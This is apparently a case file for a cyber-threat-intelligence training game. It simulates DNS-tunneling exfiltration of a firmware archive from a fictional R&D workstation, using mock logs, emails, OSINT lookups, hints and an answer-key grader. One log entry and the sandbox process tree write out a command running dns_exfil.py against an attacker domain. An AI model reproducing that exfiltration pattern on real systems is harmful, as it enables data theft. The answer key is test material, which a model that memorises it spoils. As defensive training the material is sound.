/* ==========================================================================
   SENTINEL OS // Case 10 Dataset (INC-2026-10)
   "DNS Tunneling & Covert Data Exfiltration" (Medium-Hard)
   58 Logs across 3 Hosts (RND-WKSTN-05, DNS-INT-01, FW-EDGE-01), 2 Red
   Herrings (Benign CDN Telemetry DNS & Security Agent Heartbeat),
   Hex-Encoded DNS Subdomains -> Decoder -> Sandbox + Authoritative NS IP
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS || typeof CTIOS.registerCase !== 'function') return;

  const EXFIL_TOOL_SHA256 =
    '6e1b9a40c8f2d357e1a4c9b2d0f8e315a7c2b9d4e6f1083a5c2b9e4d7a1f6c82';

  // Exact Hex-encoded DNS exfiltration chunks.
  // Concatenated hex -> From Hex in Decoder yields:
  // proj=MERIDIAN-AUTO-NAV-2026|file=lidar_firmware_v4.tar.gz|ns=198.54.132.77
  const HEX_P1 = '70726f6a3d4d4552494449414e2d4155544f2d4e41562d32';
  const HEX_P2 = '3032367c66696c653d6c696461725f6669726d776172655f';
  const HEX_P3 = '76342e7461722e677a7c6e733d3139382e35342e3133322e3737';
  const FULL_HEX = HEX_P1 + HEX_P2 + HEX_P3;

  const TUNNEL_DOMAIN = 'ns-telemetry-sync.xyz';
  const AUTH_NS_IP = '198.54.132.77';

  function buildCase10Logs() {
    const noiseTemplates = [
      { host: 'DNS-INT-01', eventType: 'DNS', source: 'named', details: 'Query TXT _dmarc.meridian-logistics.eu from 10.42.18.10 -> v=DMARC1; p=quarantine (routine mail check)', payload: { src_ip: '10.42.18.10', query: '_dmarc.meridian-logistics.eu', qtype: 'TXT' } },
      { host: 'DNS-INT-01', eventType: 'DNS', source: 'named', details: 'Query A edge-a91c82b4.cdn-metrics.cloudflare.net from 10.42.22.15 -> 104.18.26.120 (benign CDN telemetry UUID)', payload: { src_ip: '10.42.22.15', query: 'edge-a91c82b4.cdn-metrics.cloudflare.net', answer: '104.18.26.120', qtype: 'A' } },
      { host: 'RND-WKSTN-05', eventType: 'Process', source: 'edr_heartbeat.exe', details: 'Signed CrowdShield EDR heartbeat queried TXT hb-7741.sensor.crowdshield-sec.com (authorized security agent)', payload: { win_event_id: 4688, user: 'NT AUTHORITY\\SYSTEM', process_name: 'edr_heartbeat.exe', signed: true } },
      { host: 'DNS-INT-01', eventType: 'DNS', source: 'named', details: 'Query TXT hb-7741.sensor.crowdshield-sec.com from 10.42.22.15 -> 185.199.108.153 (authorized EDR heartbeat)', payload: { src_ip: '10.42.22.15', query: 'hb-7741.sensor.crowdshield-sec.com', answer: '185.199.108.153', qtype: 'TXT' } },
      { host: 'FW-EDGE-01', eventType: 'Network', source: 'pan-fw', details: 'ALLOW UDP 10.42.10.5:54102 -> 1.1.1.1:53 (upstream DNS recursion, 118 bytes)', payload: { src_ip: '10.42.10.5', dest_ip: '1.1.1.1', dest_port: 53, action: 'ALLOW' } },
      { host: 'RND-WKSTN-05', eventType: 'Process', source: 'git.exe', details: 'User MERIDIAN\\k.novotny pulled firmware docs on RND-WKSTN-05', payload: { win_event_id: 4688, user: 'MERIDIAN\\k.novotny', process_name: 'git.exe', host_ip: '10.42.22.15' } },
      { host: 'FW-EDGE-01', eventType: 'Network', source: 'pan-fw', details: 'DENY TCP 10.42.22.15:52804 -> 185.220.101.4:443 (outbound direct HTTPS blocked for R&D air-gapped VLAN)', payload: { src_ip: '10.42.22.15', dest_ip: '185.220.101.4', action: 'DENY' } },
      { host: 'DNS-INT-01', eventType: 'DNS', source: 'named', details: 'Query A api.github.com from 10.42.22.15 -> 140.82.121.4', payload: { src_ip: '10.42.22.15', query: 'api.github.com', answer: '140.82.121.4' } }
    ];

    const pinned = {
      11: {
        timestamp: '2026-12-01 02:09:14.210',
        host: 'RND-WKSTN-05',
        eventType: 'Process',
        source: 'python3.exe',
        details: 'EID 4688 Suspicious Script: python3.exe C:\\Users\\Public\\dns_exfil.py --src C:\\RnD\\MERIDIAN-AUTO-NAV-2026\\lidar_firmware_v4.tar.gz --domain ' + TUNNEL_DOMAIN + ' (SHA-256: ' + EXFIL_TOOL_SHA256 + ')',
        payload: { win_event_id: 4688, host_ip: '10.42.22.15', user: 'MERIDIAN\\k.novotny', process_name: 'python3.exe', command_line: 'python3.exe C:\\Users\\Public\\dns_exfil.py --domain ' + TUNNEL_DOMAIN, sha256: EXFIL_TOOL_SHA256 }
      },
      18: {
        timestamp: '2026-12-01 02:12:01.044',
        host: 'DNS-INT-01',
        eventType: 'DNS',
        source: 'named',
        details: 'ALERT High-Entropy DNS TXT Query (Chunk 1/3): ' + HEX_P1 + '.' + TUNNEL_DOMAIN + ' from 10.42.22.15 (forwarded to NS ' + AUTH_NS_IP + ')',
        payload: { src_ip: '10.42.22.15', host_source: 'RND-WKSTN-05', qtype: 'TXT', query: HEX_P1 + '.' + TUNNEL_DOMAIN, hex_chunk: HEX_P1, authoritative_ns: AUTH_NS_IP }
      },
      23: {
        timestamp: '2026-12-01 02:12:04.318',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'pan-fw',
        details: 'ALLOW UDP 10.42.10.5:58114 -> ' + AUTH_NS_IP + ':53 (DNS recursion to authoritative nameserver ns1.' + TUNNEL_DOMAIN + ', 412 bytes)',
        payload: { src_ip: '10.42.10.5', dest_ip: AUTH_NS_IP, dest_domain: TUNNEL_DOMAIN, dest_port: 53, bytes_out: 412 }
      },
      29: {
        timestamp: '2026-12-01 02:12:09.772',
        host: 'DNS-INT-01',
        eventType: 'DNS',
        source: 'named',
        details: 'ALERT High-Entropy DNS TXT Query (Chunk 2/3): ' + HEX_P2 + '.' + TUNNEL_DOMAIN + ' from 10.42.22.15 (forwarded to NS ' + AUTH_NS_IP + ')',
        payload: { src_ip: '10.42.22.15', host_source: 'RND-WKSTN-05', qtype: 'TXT', query: HEX_P2 + '.' + TUNNEL_DOMAIN, hex_chunk: HEX_P2, authoritative_ns: AUTH_NS_IP }
      },
      36: {
        timestamp: '2026-12-01 02:12:15.509',
        host: 'DNS-INT-01',
        eventType: 'DNS',
        source: 'named',
        details: 'ALERT High-Entropy DNS TXT Query (Chunk 3/3): ' + HEX_P3 + '.' + TUNNEL_DOMAIN + ' from 10.42.22.15 (forwarded to NS ' + AUTH_NS_IP + ')',
        payload: { src_ip: '10.42.22.15', host_source: 'RND-WKSTN-05', qtype: 'TXT', query: HEX_P3 + '.' + TUNNEL_DOMAIN, hex_chunk: HEX_P3, authoritative_ns: AUTH_NS_IP }
      },
      41: {
        timestamp: '2026-12-01 02:12:18.902',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'pan-fw',
        details: 'ALERT DNS Tunneling Volume: 1,420 consecutive TXT queries from DNS-INT-01 -> ' + AUTH_NS_IP + ':53 for *.' + TUNNEL_DOMAIN + ' (originating host: RND-WKSTN-05 10.42.22.15)',
        payload: { src_ip: '10.42.22.15', dest_ip: AUTH_NS_IP, dest_domain: TUNNEL_DOMAIN, query_count: 1420 }
      },
      48: {
        timestamp: '2026-12-01 02:14:40.118',
        host: 'RND-WKSTN-05',
        eventType: 'Process',
        source: 'python3.exe',
        details: 'Exfil manifest flushed (full hex header: ' + FULL_HEX + ') via UDP/53 TXT tunneling to ' + TUNNEL_DOMAIN,
        payload: { user: 'MERIDIAN\\k.novotny', process_name: 'python3.exe', full_hex_payload: FULL_HEX, domain: TUNNEL_DOMAIN }
      },
      54: {
        timestamp: '2026-12-01 02:18:05.004',
        host: 'DNS-INT-01',
        eventType: 'DNS',
        source: 'DNS-Anomaly-Engine',
        details: 'P2 Alert Escalated: Covert DNS TXT exfiltration detected from RND-WKSTN-05 (10.42.22.15) to ' + TUNNEL_DOMAIN + ' (' + AUTH_NS_IP + ')',
        payload: { alert_id: 'INC-2026-10', source_host: 'RND-WKSTN-05', domain: TUNNEL_DOMAIN, dest_ip: AUTH_NS_IP }
      }
    };

    const out = [];
    for (let i = 0; i < 58; i += 1) {
      const id = 'EVT-' + (10001 + i);
      if (pinned[i]) {
        out.push(Object.assign({ id: id }, pinned[i]));
        continue;
      }
      const tpl = noiseTemplates[i % noiseTemplates.length];
      const totalSec = i * 20 + 6;
      const mins = Math.floor(totalSec / 60);
      const secs = totalSec % 60;
      const ts = '2026-12-01 02:' + String(mins).padStart(2, '0') + ':' + String(secs).padStart(2, '0') + '.' + String((i * 157) % 997).padStart(3, '0');
      out.push({
        id: id,
        timestamp: ts,
        host: tpl.host,
        eventType: tpl.eventType,
        source: tpl.source,
        details: tpl.details,
        payload: Object.assign({ event_id: id }, tpl.payload)
      });
    }
    return out;
  }

  const case10 = {
    caseId: 'INC-2026-10',
    title: 'DNS Tunneling & Covert Data Exfiltration',
    shortLabel: 'INC-2026-10 — DNS Tunneling & Exfil (Medium-Hard)',
    difficulty: 'Medium-Hard',
    affectedAsset: 'RND-WKSTN-05 / DNS-INT-01 / FW-EDGE-01',

    emails: [
      {
        id: 'c10-mail-001',
        fromName: 'Network Detection SOC',
        fromEmail: 'nds-soc@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        date: '2026-12-01 02:20',
        dateHeader: 'Tue, 01 Dec 2026 02:20:00 +0000',
        subject: '[ESCALATION] High-Entropy DNS TXT Tunneling Burst on DNS-INT-01',
        snippet: '1,420+ long hex-encoded DNS TXT queries bypassed the R&D VLAN HTTPS firewall restriction via UDP/53...',
        escalated: true,
        attachments: [],
        body:
          'CTI Desk,\n\n' +
          'Even though direct outbound HTTPS is blocked on our R&D VLAN, DNS-INT-01 recorded a massive surge of high-entropy hex subdomain TXT queries forwarding to an external authoritative nameserver.\n\n' +
          'Please investigate:\n' +
          '  1. Identify the compromised R&D host and DNS tunneling domain (ignore benign Cloudflare CDN UUID lookups and CrowdShield EDR TXT heartbeats).\n' +
          '  2. Decode the hex-encoded DNS payload in **Decoder** (`From Hex`) to determine exactly which R&D project/file was exfiltrated.\n' +
          '  3. Verify the exfil script SHA-256 in **Malware Sandbox** and trace the authoritative nameserver IP via `dig`, WHOIS, Shodan, and GeoIP Map.\n\n' +
          '— Network Detection SOC',
        rawSource:
          'From: Network Detection SOC <nds-soc@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Date: Tue, 01 Dec 2026 02:20:00 +0000\n' +
          'Subject: [ESCALATION] High-Entropy DNS TXT Tunneling Burst on DNS-INT-01\n' +
          'X-Meridian-Ticket: INC-2026-10'
      },
      {
        id: 'c10-mail-002',
        fromName: 'Security Operations Engineering',
        fromEmail: 'sec-eng@meridian-logistics.eu',
        to: 'soc-team@meridian-logistics.eu',
        date: '2026-11-30 20:00',
        dateHeader: 'Mon, 30 Nov 2026 20:00:00 +0000',
        subject: 'DNS Baseline Whitelist: CrowdShield EDR & Cloudflare Telemetry',
        snippet: 'Remember that hb-*.sensor.crowdshield-sec.com TXT lookups and *.cdn-metrics.cloudflare.net are benign...',
        escalated: false,
        attachments: [],
        body:
          'Team,\n\n' +
          'Two noisy DNS patterns on DNS-INT-01 are verified corporate baselines:\n' +
          '  - `hb-*.sensor.crowdshield-sec.com` (TXT heartbeat from signed `edr_heartbeat.exe`)\n' +
          '  - `edge-*.cdn-metrics.cloudflare.net` (hex-prefixed Cloudflare CDN telemetry)\n\n' +
          '— Security Operations Engineering',
        rawSource:
          'From: Security Operations Engineering <sec-eng@meridian-logistics.eu>\n' +
          'To: soc-team@meridian-logistics.eu\n' +
          'Date: Mon, 30 Nov 2026 20:00:00 +0000\n' +
          'Subject: DNS Baseline Whitelist: CrowdShield EDR & Cloudflare Telemetry'
      }
    ],

    logs: buildCase10Logs(),

    osint: {
      hq: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },

      virustotal: {
        [EXFIL_TOOL_SHA256]: {
          indicator: EXFIL_TOOL_SHA256,
          type: 'File (Python Script)',
          label: 'Tool.Py.DNSTunnelExfil',
          verdict: 'malicious',
          detections: 39,
          totalEngines: 72,
          tags: ['dns-tunneling', 'hex-exfil', 'python'],
          metadata: {
            'File Name': 'dns_exfil.py',
            'Target Domain': TUNNEL_DOMAIN,
            'Encoding': 'Hexadecimal DNS TXT subdomain chunking'
          },
          vendors: [
            { engine: 'CrowdStrike', result: 'HackTool.Python.DnsExfil' },
            { engine: 'ESET-NOD32', result: 'Python/Exfil.DNSTunnel.A' }
          ]
        },
        [TUNNEL_DOMAIN]: {
          indicator: TUNNEL_DOMAIN,
          type: 'Domain',
          label: 'Covert DNS Tunneling C2 Domain',
          verdict: 'malicious',
          detections: 25,
          totalEngines: 92,
          tags: ['dns-tunnel', 'exfiltration', 'newly-registered'],
          metadata: {
            'Authoritative NS': 'ns1.' + TUNNEL_DOMAIN + ' (' + AUTH_NS_IP + ')',
            'Registered': '2026-11-27 UTC (4 days ago)'
          },
          vendors: [
            { engine: 'Cisco Umbrella', result: 'Malicious DNS Tunneling C2' },
            { engine: 'Proofpoint ET', result: 'ET DNS High Entropy Hex Exfiltration' }
          ]
        },
        [AUTH_NS_IP]: {
          indicator: AUTH_NS_IP,
          type: 'IPv4 Address',
          label: 'Authoritative DNS Tunnel Receiver (Chisinau, MD)',
          verdict: 'malicious',
          detections: 28,
          totalEngines: 92,
          tags: ['dns-c2', 'custom-ns', 'exfil-receiver'],
          metadata: {
            'ASN / Org': 'AS200019 AlexHost SRL (Moldova)',
            'Hostname': 'ns1.' + TUNNEL_DOMAIN
          },
          vendors: [
            { engine: 'ThreatFox', result: 'Custom DNS Tunneling Listener (UDP/53)' }
          ]
        }
      },

      whois: {
        [TUNNEL_DOMAIN]: {
          query: TUNNEL_DOMAIN,
          objectType: 'Domain',
          registrar: 'Porkbun LLC',
          created: '2026-11-27 16:08:11 UTC (4 days ago)',
          updated: '2026-11-27 16:12:00 UTC',
          expires: '2027-11-27 16:08:11 UTC',
          registrantOrg: 'Private by Design, LLC',
          registrantCountry: 'US',
          status: ['clientTransferProhibited'],
          nameServers: ['ns1.' + TUNNEL_DOMAIN],
          abuseEmail: 'abuse@porkbun.com'
        },
        [AUTH_NS_IP]: {
          query: AUTH_NS_IP,
          objectType: 'IPv4 Netblock',
          registrar: 'RIPE NCC',
          created: '2022-05-14 UTC',
          updated: '2026-11-27 UTC',
          expires: 'N/A (Allocated Netblock)',
          registrantOrg: 'AlexHost SRL — Bulletproof VPS',
          registrantCountry: 'MD',
          asn: 'AS200019',
          cidr: '198.54.132.0/24',
          status: ['ASSIGNED PA'],
          nameServers: ['ns1.' + TUNNEL_DOMAIN],
          abuseEmail: 'abuse@alexhost.md'
        }
      },

      shodanAliases: {
        [TUNNEL_DOMAIN]: AUTH_NS_IP,
        ['ns1.' + TUNNEL_DOMAIN]: AUTH_NS_IP
      },

      shodan: {
        [AUTH_NS_IP]: {
          ip: AUTH_NS_IP,
          hostnames: ['ns1.' + TUNNEL_DOMAIN, TUNNEL_DOMAIN],
          org: 'AlexHost SRL',
          isp: 'AlexHost Dedicated',
          asn: 'AS200019',
          country: 'Moldova (Chisinau)',
          lastSeen: '2026-12-01 02:05 UTC',
          services: [
            {
              port: 53,
              proto: 'UDP/DNS',
              product: 'Custom Python DNS Tunnel Listener (iodine/dnscat-style)',
              banner: 'Authoritative NS for ' + TUNNEL_DOMAIN + '\nAccepts hex-encoded TXT subdomain payloads'
            }
          ]
        }
      },

      geoip: {
        [AUTH_NS_IP]: {
          ip: AUTH_NS_IP,
          city: 'Chisinau',
          country: 'Moldova',
          lat: 47.0105,
          lon: 28.8638,
          asn: 'AS200019',
          org: 'AlexHost SRL',
          verdict: 'malicious',
          context: 'Authoritative nameserver (ns1.ns-telemetry-sync.xyz) receiving hex-encoded R&D firmware chunks over UDP/53.'
        },
        '104.18.26.120': {
          ip: '104.18.26.120',
          city: 'Amsterdam',
          country: 'Netherlands',
          lat: 52.3676,
          lon: 4.9041,
          asn: 'AS13335',
          org: 'Cloudflare Inc.',
          verdict: 'clean',
          context: 'Benign Cloudflare CDN telemetry lookups.'
        },
        '185.199.108.153': {
          ip: '185.199.108.153',
          city: 'Frankfurt',
          country: 'Germany',
          lat: 50.1109,
          lon: 8.6821,
          asn: 'AS54113',
          org: 'CrowdShield / Fastly CDN',
          verdict: 'clean',
          context: 'Authorized CrowdShield EDR heartbeat endpoint.'
        }
      },

      codePaste: [],
      threatForum: [],

      sandbox: {
        [EXFIL_TOOL_SHA256]: {
          filename: 'dns_exfil.py',
          sha256: EXFIL_TOOL_SHA256,
          fileType: 'Python 3 Script (DNS Tunnel Exfiltrator)',
          size: '9.4 KB',
          verdict: 'malicious',
          score: 91,
          threatLabel: 'Covert DNS TXT Exfiltration Utility',
          environment: 'Windows 11 x64 Isolated Sandbox (Detonated 120s)',
          processTree: [
            { depth: 0, name: 'python3.exe', pid: '5190', cmdline: 'python3.exe C:\\Users\\Public\\dns_exfil.py --src C:\\RnD\\MERIDIAN-AUTO-NAV-2026\\lidar_firmware_v4.tar.gz --domain ' + TUNNEL_DOMAIN }
          ],
          networkActivity: [
            { type: 'DNS TXT Tunnel', dest: '*.' + TUNNEL_DOMAIN + ' -> NS ' + AUTH_NS_IP + ':53', details: 'Hex-encodes 24-byte chunks into 48-char subdomain labels' }
          ],
          persistence: [
            { kind: 'Staging Script', path: 'C:\\Users\\Public\\dns_exfil.py', value: 'Invoked manually via compromised R&D workstation session' }
          ],
          strings: [
            'TARGET_DOMAIN = "' + TUNNEL_DOMAIN + '"',
            'AUTH_NS_IP = "' + AUTH_NS_IP + '"',
            'ENCODING = "hex_labels_48"',
            'MANIFEST_HEX = "' + FULL_HEX + '"'
          ]
        }
      },

      strings: {
        'dns_exfil.py': {
          name: 'dns_exfil.py (C:\\Users\\Public\\dns_exfil.py)',
          lines: [
            'TARGET_DOMAIN=' + TUNNEL_DOMAIN,
            'AUTH_NS=' + AUTH_NS_IP,
            'ENCODING=HEX',
            FULL_HEX
          ]
        }
      },

      httpHeaders: {},
      dns: {
        [TUNNEL_DOMAIN]: {
          NS: [TUNNEL_DOMAIN + '. 300 IN NS ns1.' + TUNNEL_DOMAIN + '.'],
          A: ['ns1.' + TUNNEL_DOMAIN + '. 300 IN A ' + AUTH_NS_IP],
          TXT: [TUNNEL_DOMAIN + '. 60 IN TXT "ack=ok;seq=1420"']
        }
      }
    },

    teamchat: {
      triageChannelName: 'inc-2026-10-triage',
      triageTopic: 'DNS Tunneling & Covert R&D Exfiltration · RND-WKSTN-05 / DNS-INT-01',
      triageMessages: [
        {
          author: 'Network Detection SOC',
          initials: 'ND',
          role: 'SOC Alert',
          kind: 'bot',
          time: '02:20',
          body:
            'Medium-Hard Incident Opened (INC-2026-10): High-entropy DNS TXT queries bypassed R&D HTTPS egress blocks. Isolate the tunneling domain, decode the hex labels in Decoder, and trace the authoritative NS IP.'
        }
      ],
      dmMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: '02:21',
          body:
            'When HTTPS is blocked on sensitive VLANs, attackers tunnel over UDP/53 DNS. Rule out the two whitelisted DNS baselines from Mail Client first, then use Regex in LogViewer to grab the hex subdomain chunks (or inspect `dns_exfil.py` in Sandbox/Terminal) and decode them with `From Hex` in Decoder.'
        }
      ],
      hints: [
        {
          id: 'h10-1',
          question: 'How do I isolate the real DNS tunneling queries from noise?',
          reply:
            'Ignore `crowdshield-sec.com` and `cdn-metrics.cloudflare.net` per SecOps email. Filter LogViewer with Regex `[0-9a-f]{40,}` to immediately surface the three 48+ char hex subdomain chunks targeting `ns-telemetry-sync.xyz`.'
        },
        {
          id: 'h10-2',
          question: 'How do I decode the exfiltrated project/file name?',
          reply:
            'Concatenate the 3 hex chunks from EVT-10019, EVT-10030, and EVT-10037 (or copy the full hex manifest in EVT-10049 / `strings dns_exfil.py`) and run `From Hex` in **Decoder**.'
        },
        {
          id: 'h10-3',
          question: 'How do I verify the attacker\'s authoritative nameserver IP?',
          reply:
            'Run `dig ns-telemetry-sync.xyz NS` in Terminal or query `ns-telemetry-sync.xyz` in WHOIS / Shodan / GeoIP Map to confirm `198.54.132.77`.'
        }
      ]
    },

    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      tlpOptions: [
        { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
        { value: 'TLP:GREEN', label: 'TLP:GREEN — Community-wide sharing' },
        { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited organizational need-to-know' },
        { value: 'TLP:RED', label: 'TLP:RED — Named recipients only' }
      ],
      fields: [
        {
          key: 'sourceHost',
          label: 'Compromised Source Host',
          hint: 'R&D workstation originating the DNS tunneling queries',
          placeholder: 'e.g. RND-WKSTN-XX',
          stixType: 'host'
        },
        {
          key: 'tunnelDomain',
          label: 'DNS Tunneling Domain',
          hint: 'External domain receiving hex-encoded TXT queries',
          placeholder: 'e.g. ns-....xyz',
          stixType: 'domain'
        },
        {
          key: 'authNsIp',
          label: 'Authoritative C2 IP Address',
          hint: 'IPv4 of the attacker\'s custom DNS listener (UDP/53)',
          placeholder: 'e.g. 198.54.x.x',
          stixType: 'ipv4'
        },
        {
          key: 'decodedArtifact',
          label: 'Decoded Exfiltrated Data / Artifact Name',
          hint: 'Project ID or filename decoded via From Hex in Decoder',
          placeholder: 'e.g. lidar_firmware_... or MERIDIAN-AUTO-NAV-2026',
          stixType: 'artifact'
        }
      ],
      mitreOptions: [
        { id: 'T1071.004', name: 'Application Layer Protocol: DNS', tactic: 'Command and Control', correct: true, reason: 'Covert C2 and data transfer conducted over DNS TXT queries to ns-telemetry-sync.xyz.' },
        { id: 'T1048.003', name: 'Exfiltration Over Unencrypted Non-C2 Protocol', tactic: 'Exfiltration', correct: true, reason: 'R&D firmware archive exfiltrated over cleartext UDP/53 DNS queries bypassing HTTPS blocks.' },
        { id: 'T1132.001', name: 'Data Encoding: Standard Encoding', tactic: 'Command and Control', correct: true, reason: 'Exfiltrated data encoded as hexadecimal subdomain labels.' },
        { id: 'T1558.003', name: 'Kerberoasting', tactic: 'Credential Access', correct: false, reason: 'Distractor: No Active Directory Kerberos TGS abuse occurred.' },
        { id: 'T1505.003', name: 'Web Shell', tactic: 'Persistence', correct: false, reason: 'Distractor: No web server or web shell was involved.' }
      ],
      evaluate: function (draft, normalize, normalizePayload) {
        const items = [];

        const h = String(draft.sourceHost || '').trim().toUpperCase();
        if (h === 'RND-WKSTN-05' || h === '10.42.22.15') {
          items.push({ label: 'Compromised Source Host', status: 'pass', detail: 'Accurate. RND-WKSTN-05 (10.42.22.15) executed dns_exfil.py and originated all tunneling queries.' });
        } else {
          items.push({ label: 'Compromised Source Host', status: 'miss', detail: 'Identify the R&D workstation running dns_exfil.py and originating the hex DNS queries.' });
        }

        const dom = normalize(draft.tunnelDomain || '');
        if (dom === TUNNEL_DOMAIN || dom === 'ns1.' + TUNNEL_DOMAIN) {
          items.push({ label: 'DNS Tunneling Domain', status: 'pass', detail: 'Accurate. ns-telemetry-sync.xyz received 1,420+ hex-encoded TXT exfiltration queries.' });
        } else {
          items.push({ label: 'DNS Tunneling Domain', status: 'miss', detail: 'Identify the newly registered external domain receiving high-entropy hex TXT queries.' });
        }

        const ip = normalize(draft.authNsIp || '');
        if (ip === AUTH_NS_IP) {
          items.push({ label: 'Authoritative C2 IP Address', status: 'pass', detail: 'Accurate. 198.54.132.77 (Chisinau, MD) hosted the authoritative DNS tunnel listener.' });
        } else {
          items.push({ label: 'Authoritative C2 IP Address', status: 'miss', detail: 'Verify the authoritative nameserver IPv4 via FW-EDGE-01 logs, dig, WHOIS, or Shodan.' });
        }

        const art = normalizePayload(draft.decodedArtifact || '');
        if (art.indexOf('lidar_firmware_v4') !== -1 || art.indexOf('meridian-auto-nav-2026') !== -1) {
          items.push({ label: 'Decoded Exfiltrated Data / Artifact', status: 'pass', detail: 'Confirmed. Decoded hex payload reveals MERIDIAN-AUTO-NAV-2026 / lidar_firmware_v4.tar.gz.' });
        } else {
          items.push({ label: 'Decoded Exfiltrated Data / Artifact', status: 'miss', detail: 'Decode the hex subdomain chunks via From Hex in Decoder to extract the stolen project ID or firmware filename.' });
        }

        return items;
      }
    }
  };

  CTIOS.registerCase(case10);
})(window);
